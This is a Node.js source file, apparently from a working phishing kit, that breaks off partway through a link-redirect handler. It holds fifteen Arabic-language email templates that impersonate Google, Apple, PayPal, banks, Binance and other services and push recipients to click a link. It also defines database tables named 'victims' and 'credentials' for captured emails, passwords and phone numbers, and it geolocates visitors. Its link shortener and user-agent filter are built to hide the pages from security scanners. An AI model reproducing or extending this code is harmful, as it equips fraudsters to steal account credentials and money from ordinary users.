require('dotenv').config();
const fs = require("fs");
const express = require("express");
var cors = require('cors');
var bodyParser = require('body-parser');
const fetch = require('node-fetch');
const TelegramBot = require('node-telegram-bot-api');
const twilio = require('twilio');
const { Pool } = require('pg');
const { Parser } = require('json2csv');
const schedule = require('node-schedule');
const nodemailer = require('nodemailer');
const bot = new TelegramBot(process.env["bot"], {polling: true});

// Email templates with CID embedded logos for maximum compatibility
const emailTemplates = {
    google: { 
        name: "Google", 
        from: "no-reply@accounts.google.com", 
        subject: "تنبيه أمان مهم لحسابك في Google",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#ffffff;font-family:Roboto,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#ffffff"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;"><tr><td style="padding:20px 0;text-align:center;"><img src="${cid}" alt="Google" style="height:40px;width:auto;"></td></tr><tr><td style="padding:30px 0;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td align="center" style="padding-bottom:30px;"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="width:72px;height:72px;background:#4285f4;border-radius:50%;text-align:center;"><span style="font-size:32px;line-height:72px;color:#fff;">🛡</span></td></tr></table></td></tr><tr><td style="font-size:24px;color:#202124;text-align:center;padding-bottom:24px;">تنبيه أمان مهم</td></tr><tr><td style="font-size:14px;color:#5f6368;line-height:24px;text-align:center;padding-bottom:30px;">${body}</td></tr><tr><td align="center" style="padding-bottom:30px;"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#1a73e8;border-radius:4px;"><a href="${link}" style="display:inline-block;padding:12px 24px;font-size:14px;color:#ffffff;text-decoration:none;font-weight:500;">مراجعة النشاط</a></td></tr></table></td></tr></table></td></tr><tr><td style="border-top:1px solid #e0e0e0;padding:20px 0;font-size:12px;color:#5f6368;text-align:center;">© ${new Date().getFullYear()} Google LLC, 1600 Amphitheatre Parkway, Mountain View, CA 94043</td></tr></table></td></tr></table></body></html>`
    },
    facebook: { 
        name: "Facebook", 
        from: "security@facebookmail.com", 
        subject: "تم الكشف عن محاولة تسجيل دخول جديدة",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f0f2f5;font-family:Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f0f2f5"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:8px;overflow:hidden;"><tr><td style="background:#1877f2;padding:20px;text-align:center;"><img src="${cid}" alt="Facebook" style="height:40px;width:auto;"></td></tr><tr><td style="padding:30px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:20px;color:#1c1e21;padding-bottom:20px;">مرحباً،</td></tr><tr><td style="font-size:16px;color:#606770;line-height:26px;padding-bottom:30px;">${body}</td></tr><tr><td style="padding-bottom:30px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#1877f2;border-radius:6px;text-align:center;"><a href="${link}" style="display:block;padding:14px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:bold;">تأمين الحساب</a></td></tr></table></td></tr><tr><td style="font-size:13px;color:#90949c;">إذا لم تقم بهذا النشاط، يُرجى تأمين حسابك فوراً.</td></tr></table></td></tr><tr><td style="background:#f5f6f7;padding:20px;text-align:center;font-size:12px;color:#8a8d91;">Meta Platforms, Inc.، 1 Hacker Way، Menlo Park، CA 94025</td></tr></table></td></tr></table></body></html>`
    },
    instagram: { 
        name: "Instagram", 
        from: "security@mail.instagram.com", 
        subject: "لقد لاحظنا محاولة تسجيل دخول غير معتادة",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,Segoe UI,Roboto,Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#fafafa"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border:1px solid #dbdbdb;"><tr><td style="padding:30px;text-align:center;border-bottom:1px solid #dbdbdb;"><img src="${cid}" alt="Instagram" style="height:52px;width:auto;"></td></tr><tr><td style="padding:40px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:16px;color:#262626;line-height:26px;text-align:center;padding-bottom:30px;">${body}</td></tr><tr><td align="center" style="padding-bottom:30px;"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#0095f6;border-radius:8px;"><a href="${link}" style="display:inline-block;padding:14px 48px;font-size:14px;color:#ffffff;text-decoration:none;font-weight:600;">تأكيد هويتك</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:20px;text-align:center;font-size:12px;color:#8e8e8e;">© Instagram من Meta</td></tr></table></td></tr></table></body></html>`
    },
    whatsapp: { 
        name: "WhatsApp", 
        from: "noreply@support.whatsapp.com", 
        subject: "تم طلب رمز التحقق الخاص بك",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f0f0f0;font-family:Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f0f0f0"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:12px;overflow:hidden;"><tr><td style="background:#00a884;padding:24px;text-align:center;"><img src="${cid}" alt="WhatsApp" style="height:48px;width:auto;"></td></tr><tr><td style="padding:40px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td align="center" style="padding-bottom:30px;"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="width:80px;height:80px;background:#25d366;border-radius:50%;text-align:center;"><span style="font-size:40px;line-height:80px;color:#fff;">✓</span></td></tr></table></td></tr><tr><td style="font-size:16px;color:#41525d;line-height:26px;text-align:center;padding-bottom:30px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#00a884;border-radius:24px;"><a href="${link}" style="display:inline-block;padding:14px 56px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:bold;">التحقق الآن</a></td></tr></table></td></tr></table></td></tr><tr><td style="background:#f7f8fa;padding:20px;text-align:center;font-size:12px;color:#8696a0;">© WhatsApp LLC | Meta</td></tr></table></td></tr></table></body></html>`
    },
    apple: { 
        name: "Apple", 
        from: "noreply@email.apple.com", 
        subject: "تم قفل Apple ID الخاص بك",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f5f5f7;font-family:-apple-system,BlinkMacSystemFont,SF Pro Display,Segoe UI,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f5f5f7"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;"><tr><td style="padding:40px;text-align:center;border-bottom:1px solid #d2d2d7;"><img src="${cid}" alt="Apple" style="height:52px;width:auto;"></td></tr><tr><td style="padding:40px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:28px;color:#1d1d1f;text-align:center;font-weight:600;padding-bottom:24px;">Apple ID</td></tr><tr><td style="font-size:17px;color:#1d1d1f;line-height:28px;text-align:center;padding-bottom:36px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#0071e3;border-radius:12px;"><a href="${link}" style="display:inline-block;padding:14px 36px;font-size:17px;color:#ffffff;text-decoration:none;font-weight:500;">إلغاء قفل الحساب</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:28px;text-align:center;font-size:12px;color:#86868b;">TM and © ${new Date().getFullYear()} Apple Inc. One Apple Park Way, Cupertino, CA 95014</td></tr></table></td></tr></table></body></html>`
    },
    microsoft: { 
        name: "Microsoft", 
        from: "account-security-noreply@accountprotection.microsoft.com", 
        subject: "تنبيه أمان غير عادي لحساب Microsoft",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f2f2f2;font-family:Segoe UI,Tahoma,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f2f2f2"><tr><td align="center" style="padding:40px 20px;"><table width="550" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;"><tr><td style="padding:24px 40px;border-bottom:1px solid #e5e5e5;"><img src="${cid}" alt="Microsoft" style="height:24px;width:auto;"></td></tr><tr><td style="padding:40px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:24px;color:#1a1a1a;font-weight:600;padding-bottom:20px;">تنبيه أمان حساب Microsoft</td></tr><tr><td style="font-size:15px;color:#505050;line-height:26px;padding-bottom:28px;">${body}</td></tr><tr><td style="padding-bottom:28px;"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#0067b8;"><a href="${link}" style="display:inline-block;padding:12px 28px;font-size:15px;color:#ffffff;text-decoration:none;font-weight:600;">تأمين حسابك</a></td></tr></table></td></tr></table></td></tr><tr><td style="background:#f2f2f2;padding:20px 40px;font-size:11px;color:#666;text-align:center;">Microsoft Corporation, One Microsoft Way, Redmond, WA 98052</td></tr></table></td></tr></table></body></html>`
    },
    amazon: { 
        name: "Amazon", 
        from: "auto-confirm@amazon.com", 
        subject: "هناك مشكلة في حسابك على Amazon",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#eaeded;font-family:Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#eaeded"><tr><td align="center" style="padding:30px 20px;"><table width="550" cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#232f3e;padding:18px 30px;"><img src="${cid}" alt="Amazon" style="height:32px;width:auto;"></td></tr><tr><td style="background:#ffffff;padding:36px 30px;border:1px solid #ddd;border-top:none;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:16px;color:#111;padding-bottom:16px;font-weight:600;">مرحباً،</td></tr><tr><td style="font-size:14px;color:#333;line-height:24px;padding-bottom:28px;">${body}</td></tr><tr><td><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:linear-gradient(to bottom,#f7dfa5,#f0c14b);border:1px solid #a88734;border-radius:3px;"><a href="${link}" style="display:inline-block;padding:10px 28px;font-size:14px;color:#111;text-decoration:none;">تأكيد حسابك</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:20px;text-align:center;font-size:11px;color:#555;">© ${new Date().getFullYear()} Amazon.com, Inc.</td></tr></table></td></tr></table></body></html>`
    },
    paypal: { 
        name: "PayPal", 
        from: "service@paypal.com", 
        subject: "إجراء مطلوب: تم تقييد حسابك مؤقتاً",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f5f7fa;font-family:Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f5f7fa"><tr><td align="center" style="padding:40px 20px;"><table width="550" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:8px;overflow:hidden;"><tr><td style="background:#003087;padding:28px;text-align:center;"><img src="${cid}" alt="PayPal" style="height:32px;width:auto;"></td></tr><tr><td style="padding:44px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:26px;color:#2c2e2f;text-align:center;font-weight:500;padding-bottom:20px;">نحتاج مساعدتك</td></tr><tr><td style="font-size:16px;color:#687173;line-height:28px;text-align:center;padding-bottom:36px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#0070ba;border-radius:24px;"><a href="${link}" style="display:inline-block;padding:16px 52px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:bold;">تأكيد الحساب</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:24px;text-align:center;font-size:12px;color:#687173;">PayPal, Inc. | 2211 North First Street | San Jose, CA 95131</td></tr></table></td></tr></table></body></html>`
    },
    netflix: { 
        name: "Netflix", 
        from: "info@mailer.netflix.com", 
        subject: "مطلوب إجراء: تحديث معلومات الدفع",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#141414;font-family:Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#141414"><tr><td align="center" style="padding:40px 20px;"><table width="550" cellpadding="0" cellspacing="0" border="0" style="background:#000000;"><tr><td style="padding:28px 40px;"><img src="${cid}" alt="Netflix" style="height:36px;width:auto;"></td></tr><tr><td style="padding:0 40px 44px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:32px;color:#ffffff;font-weight:700;padding-bottom:28px;">مرحباً،</td></tr><tr><td style="font-size:16px;color:#b3b3b3;line-height:28px;padding-bottom:36px;">${body}</td></tr><tr><td><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#e50914;border-radius:4px;"><a href="${link}" style="display:inline-block;padding:16px 36px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:bold;">تحديث معلومات الدفع</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:28px 40px;font-size:13px;color:#757575;">Netflix, Inc. | Los Gatos, California, USA</td></tr></table></td></tr></table></body></html>`
    },
    bank: { 
        name: "البنك", 
        from: "alerts@secure-bank.com", 
        subject: "تنبيه أمني: تم رصد معاملة مشبوهة",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f4f4f4;font-family:Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f4f4f4"><tr><td align="center" style="padding:40px 20px;"><table width="550" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:12px;overflow:hidden;"><tr><td style="background:linear-gradient(135deg,#1a5336,#2d7a4f);padding:32px;text-align:center;"><span style="font-size:32px;font-weight:bold;color:#fff;">🏦 البنك</span><br><span style="font-size:14px;color:rgba(255,255,255,0.85);">الخدمات المصرفية الآمنة</span></td></tr><tr><td style="padding:36px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#fff3cd;border:1px solid #ffc107;border-radius:8px;padding:16px;font-size:14px;color:#856404;">⚠️ تنبيه أمني: تم رصد نشاط غير معتاد على حسابك</td></tr><tr><td style="height:24px;"></td></tr><tr><td style="font-size:15px;color:#333;line-height:26px;padding-bottom:32px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#1a5336;border-radius:8px;"><a href="${link}" style="display:inline-block;padding:16px 52px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:bold;">تأكيد المعاملة</a></td></tr></table></td></tr></table></td></tr><tr><td style="background:#f8f9fa;padding:20px;text-align:center;font-size:12px;color:#666;">هذه رسالة آلية من نظام الأمان المصرفي</td></tr></table></td></tr></table></body></html>`
    },
    uber: { 
        name: "Uber", 
        from: "noreply@uber.com", 
        subject: "رحلتك القادمة - تأكيد مطلوب",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f6f6f6;font-family:Uber Move,Helvetica,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f6f6f6"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:8px;overflow:hidden;"><tr><td style="background:#000000;padding:24px;text-align:center;"><span style="font-size:28px;font-weight:bold;color:#fff;">Uber</span></td></tr><tr><td style="padding:36px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:18px;color:#000;font-weight:600;padding-bottom:16px;">مرحباً،</td></tr><tr><td style="font-size:15px;color:#545454;line-height:26px;padding-bottom:28px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#000000;border-radius:8px;"><a href="${link}" style="display:inline-block;padding:14px 48px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:600;">تأكيد الحساب</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:24px;text-align:center;font-size:12px;color:#8b8b8b;">© ${new Date().getFullYear()} Uber Technologies Inc.</td></tr></table></td></tr></table></body></html>`
    },
    spotify: { 
        name: "Spotify", 
        from: "no-reply@spotify.com", 
        subject: "تنبيه أمني: تم تسجيل دخول جديد",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#121212;font-family:Circular,Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#121212"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#181818;border-radius:8px;overflow:hidden;"><tr><td style="padding:32px;text-align:center;"><span style="font-size:32px;font-weight:bold;color:#1DB954;">● Spotify</span></td></tr><tr><td style="padding:0 36px 36px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:24px;color:#ffffff;font-weight:700;padding-bottom:20px;">مرحباً،</td></tr><tr><td style="font-size:15px;color:#b3b3b3;line-height:26px;padding-bottom:28px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#1DB954;border-radius:500px;"><a href="${link}" style="display:inline-block;padding:14px 56px;font-size:16px;color:#000000;text-decoration:none;font-weight:700;">تأمين الحساب</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:24px;text-align:center;font-size:12px;color:#535353;">© ${new Date().getFullYear()} Spotify AB</td></tr></table></td></tr></table></body></html>`
    },
    discord: { 
        name: "Discord", 
        from: "noreply@discord.com", 
        subject: "تسجيل دخول من موقع جديد",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#36393f;font-family:Whitney,Helvetica Neue,Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#36393f"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#2f3136;border-radius:5px;overflow:hidden;"><tr><td style="padding:32px;text-align:center;"><span style="font-size:28px;font-weight:bold;color:#5865F2;">Discord</span></td></tr><tr><td style="padding:0 32px 32px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:16px;color:#ffffff;line-height:26px;padding-bottom:24px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#5865F2;border-radius:3px;"><a href="${link}" style="display:inline-block;padding:12px 40px;font-size:14px;color:#ffffff;text-decoration:none;font-weight:600;">التحقق من الهوية</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:20px;text-align:center;font-size:11px;color:#72767d;">أرسلت من Discord • San Francisco, CA</td></tr></table></td></tr></table></body></html>`
    },
    binance: { 
        name: "Binance", 
        from: "do-not-reply@binance.com", 
        subject: "تنبيه أمني: نشاط مشبوه على حسابك",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#0b0e11;font-family:IBM Plex Sans,Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#0b0e11"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#1e2329;border-radius:8px;overflow:hidden;"><tr><td style="padding:28px;text-align:center;border-bottom:1px solid #2b3139;"><span style="font-size:28px;font-weight:bold;color:#F0B90B;">◆ Binance</span></td></tr><tr><td style="padding:32px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#2b3139;border-radius:8px;padding:16px;margin-bottom:20px;"><span style="font-size:14px;color:#F0B90B;">⚠️ تحذير أمني</span></td></tr><tr><td style="height:20px;"></td></tr><tr><td style="font-size:15px;color:#eaecef;line-height:26px;padding-bottom:28px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#F0B90B;border-radius:4px;"><a href="${link}" style="display:inline-block;padding:14px 48px;font-size:14px;color:#0b0e11;text-decoration:none;font-weight:600;">تأمين الحساب</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:20px;text-align:center;font-size:11px;color:#5e6673;">© ${new Date().getFullYear()} Binance</td></tr></table></td></tr></table></body></html>`
    },
    telegram_app: { 
        name: "Telegram", 
        from: "noreply@telegram.org", 
        subject: "رمز تسجيل الدخول الخاص بك",
        template: (link, body, cid) => `<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"></head><body style="margin:0;padding:0;background:#f4f4f5;font-family:-apple-system,BlinkMacSystemFont,Roboto,Helvetica,Arial,sans-serif;"><table width="100%" cellpadding="0" cellspacing="0" border="0" bgcolor="#f4f4f5"><tr><td align="center" style="padding:40px 20px;"><table width="520" cellpadding="0" cellspacing="0" border="0" style="background:#ffffff;border-radius:12px;overflow:hidden;"><tr><td style="padding:32px;text-align:center;"><span style="font-size:48px;">✈️</span><br><span style="font-size:24px;font-weight:600;color:#0088cc;">Telegram</span></td></tr><tr><td style="padding:0 32px 32px;"><table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td style="font-size:16px;color:#222;line-height:28px;text-align:center;padding-bottom:28px;">${body}</td></tr><tr><td align="center"><table cellpadding="0" cellspacing="0" border="0"><tr><td style="background:#0088cc;border-radius:8px;"><a href="${link}" style="display:inline-block;padding:14px 56px;font-size:16px;color:#ffffff;text-decoration:none;font-weight:600;">تأكيد الهوية</a></td></tr></table></td></tr></table></td></tr><tr><td style="padding:20px;text-align:center;font-size:12px;color:#8e8e93;">Telegram Messenger</td></tr></table></td></tr></table></body></html>`
    }
};

// Email sending state
const emailState = new Map();

// PostgreSQL Database
const pool = new Pool({ connectionString: process.env.DATABASE_URL });

// Blocked IPs storage
const blockedIPs = new Map();
// Click tracking
const linkClicks = new Map();
// Internal URL shortener storage
const shortLinks = new Map();
// Password protected links
const protectedLinks = new Map();
// Link expiry times
const linkExpiry = new Map();
// GeoFencing rules
const geoFences = new Map();
// Anti-bot detection
const botSignatures = ['bot', 'crawler', 'spider', 'scraper', 'curl', 'wget', 'python', 'java', 'libwww', 'go-http'];
// Statistics cache
const statsCache = new Map();
// User settings (VPN blocking, whitelist, etc)
const userSettings = new Map();
// Waiting for QR Code input
const waitingQRCode = new Set();
// Waiting for whitelist countries input
const waitingWhitelist = new Set();
// Bulk email state
const bulkEmailState = new Map();
// Scheduled emails
const scheduledEmails = new Map();

// Initialize Database Tables
async function initDB() {
    try {
        await pool.query(`
            CREATE TABLE IF NOT EXISTS victims (
                id SERIAL PRIMARY KEY,
                user_id VARCHAR(50),
                ip VARCHAR(50),
                country VARCHAR(100),
                city VARCHAR(100),
                device VARCHAR(200),
                browser VARCHAR(200),
                os VARCHAR(100),
                screen VARCHAR(50),
                template VARCHAR(50),
                is_vpn BOOLEAN DEFAULT false,
                latitude DECIMAL(10, 8),
                longitude DECIMAL(11, 8),
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE IF NOT EXISTS credentials (
                id SERIAL PRIMARY KEY,
                user_id VARCHAR(50),
                platform VARCHAR(50),
                email VARCHAR(200),
                password VARCHAR(200),
                phone VARCHAR(50),
                extra_data TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE IF NOT EXISTS bot_users (
                id SERIAL PRIMARY KEY,
                chat_id BIGINT UNIQUE,
                username VARCHAR(100),
                first_name VARCHAR(100),
                discord_webhook TEXT,
                vip_countries TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE IF NOT EXISTS link_clicks (
                id SERIAL PRIMARY KEY,
                user_id VARCHAR(50),
                template VARCHAR(50),
                ip VARCHAR(50),
                user_agent TEXT,
                is_bot BOOLEAN DEFAULT false,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE IF NOT EXISTS blocked_ips (
                id SERIAL PRIMARY KEY,
                user_id VARCHAR(50),
                ip VARCHAR(50),
                reason VARCHAR(200),
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE IF NOT EXISTS scheduled_sms (
                id SERIAL PRIMARY KEY,
                user_id VARCHAR(50),
                phone_numbers TEXT,
                message TEXT,
                scheduled_time TIMESTAMP,
                status VARCHAR(20) DEFAULT 'pending',
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
        `);
        console.log("✅ Database initialized!");
    } catch(e) {
        console.log("DB Error:", e.message);
    }
}
initDB();

// Twilio Client
const twilioClient = process.env.TWILIO_SID && process.env.TWILIO_TOKEN ? twilio(process.env.TWILIO_SID, process.env.TWILIO_TOKEN) : null;
var jsonParser=bodyParser.json({limit:1024*1024*20, type:'application/json'});
var urlencodedParser=bodyParser.urlencoded({ extended:true,limit:1024*1024*20,type:'application/x-www-form-urlencoded' });
const app = express();
app.use(jsonParser);
app.use(urlencodedParser);
app.use(cors());
app.use('/public', express.static('public'));
app.set("view engine", "ejs");

//Modify your URL here
var hostURL="https://fed69ce2-6810-412c-85fd-7e62a365583c-00-366sbfiml6jsf.sisko.replit.dev";
//TOGGLE for Shorters - Now enabled by default
var use1pt=true;

// VPN Detection API
async function checkVPN(ip) {
    try {
        const res = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,proxy,hosting`);
        const data = await res.json();
        return {
            country: data.country || 'Unknown',
            city: data.city || 'Unknown',
            isVPN: data.proxy || data.hosting || false
        };
    } catch(e) {
        return { country: 'Unknown', city: 'Unknown', isVPN: false };
    }
}

// Save victim to database
async function saveVictim(userId, ip, template, deviceInfo = {}) {
    try {
        const vpnData = await checkVPN(ip);
        await pool.query(
            `INSERT INTO victims (user_id, ip, country, city, device, browser, os, screen, template, is_vpn) 
             VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10)`,
            [userId, ip, vpnData.country, vpnData.city, deviceInfo.device || '', deviceInfo.browser || '', 
             deviceInfo.os || '', deviceInfo.screen || '', template, vpnData.isVPN]
        );
        return vpnData;
    } catch(e) {
        console.log("Save victim error:", e.message);
        return { country: 'Unknown', city: 'Unknown', isVPN: false };
    }
}

// Save credentials to database
async function saveCredentials(userId, platform, email, password, phone = '', extra = '') {
    try {
        await pool.query(
            `INSERT INTO credentials (user_id, platform, email, password, phone, extra_data) VALUES ($1, $2, $3, $4, $5, $6)`,
            [userId, platform, email, password, phone, extra]
        );
    } catch(e) {
        console.log("Save creds error:", e.message);
    }
}

// Save bot user
async function saveBotUser(chatId, username, firstName) {
    try {
        await pool.query(
            `INSERT INTO bot_users (chat_id, username, first_name) VALUES ($1, $2, $3) ON CONFLICT (chat_id) DO NOTHING`,
            [chatId, username || '', firstName || '']
        );
    } catch(e) {}
}

// Internal URL Shortener - No external services
function generateShortCode(length = 6) {
  const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let result = '';
  for (let i = 0; i < length; i++) result += chars.charAt(Math.floor(Math.random() * chars.length));
  return result;
}

function getShortUrl(url) {
  const code = generateShortCode(6);
  shortLinks.set(code, url);
  return `${hostURL}/s/${code}`;
}

// Anti-Bot Detection
function isBot(userAgent) {
  if (!userAgent) return true;
  const ua = userAgent.toLowerCase();
  return botSignatures.some(sig => ua.includes(sig));
}

// Check link expiry
function isLinkExpired(code) {
  const expiry = linkExpiry.get(code);
  if (!expiry) return false;
  return Date.now() > expiry;
}

// QR Code Generator endpoint
app.get("/qr/:text", (req, res) => {
  const text = decodeURIComponent(req.params.text);
  const qrUrl = `https://api.qrserver.com/v1/create-qr-code/?size=300x300&data=${encodeURIComponent(text)}`;
  res.redirect(qrUrl);
});

// Short URL redirect handler
app.get("/s/:code", async (req, res) => {
  const code = req.params.code;
  const originalUrl = shortLinks.get(code);
  
  if (!originalUrl) {
    return res.status(404).send("Link not found or expired");
  }
  
  // Check expiry
  if (isLinkExpired(code)) {
    shortLinks.delete(code);
    linkExpiry.delete(code);
    return res.status(410).send("This link has expired");
  }
  
  // Check password protection
  const password = protectedLinks.get(code);
  if (password && !req.query.p) {
    return res.render("password", { code: code, a: hostURL });
  }
  if (password && req.query.p !== password) {
    return res.status(403).send("Invalid password");
  }
  
  // Anti-bot check
  if (isBot(req.headers['user-agent'])) {
    return res.status(403).send("Access denied");
  }
  
